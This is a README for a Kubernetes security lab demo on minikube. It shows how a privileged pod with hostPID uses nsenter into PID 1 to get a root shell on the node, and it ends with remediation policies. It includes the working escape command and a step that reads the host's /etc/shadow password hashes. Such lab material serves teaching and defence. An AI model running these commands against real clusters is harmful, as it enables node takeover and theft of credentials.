# Demo 25: HostPID + nsenter — Node-Level Escape

## Overview

Demonstrates how a pod with `hostPID: true` and a privileged security context can escape the container boundary and gain full access to the underlying Kubernetes node using `nsenter`.

## Attack Vector

When a pod has `hostPID: true`, it shares the host's PID namespace. Combined with `privileged: true`, an attacker can use `nsenter` to enter the namespaces of PID 1 (the host's init process), effectively escaping the container entirely.

## Prerequisites

```bash
minikube start
```

## Running the Demo

```bash
# Run the automated attack script
bash attack.sh

# For the interactive escape, run manually:
kubectl exec -it spy -- nsenter -t 1 -m -u -i -n -p -- bash

# Once on the host:
hostname          # shows the minikube node hostname
cat /etc/shadow   # host's shadow file (password hashes)
whoami            # root on the node
```

## What This Proves

- `hostPID` lets a container see all host processes
- `nsenter -t 1` enters the mount/network/PID namespaces of PID 1 (host init)
- The attacker gets a full root shell on the node
- From the node, the attacker can access kubelet credentials, other pods' data, and more

## Remediation

1. **Never allow `hostPID: true`** in production workloads
2. **Never allow `privileged: true`** unless absolutely necessary
3. Use **PodSecurityAdmission** (PSA) with `restricted` profile to block both settings
4. Use **OPA/Gatekeeper** or **Kyverno** policies to deny hostPID pods

## Cleanup

```bash
bash cleanup.sh
```
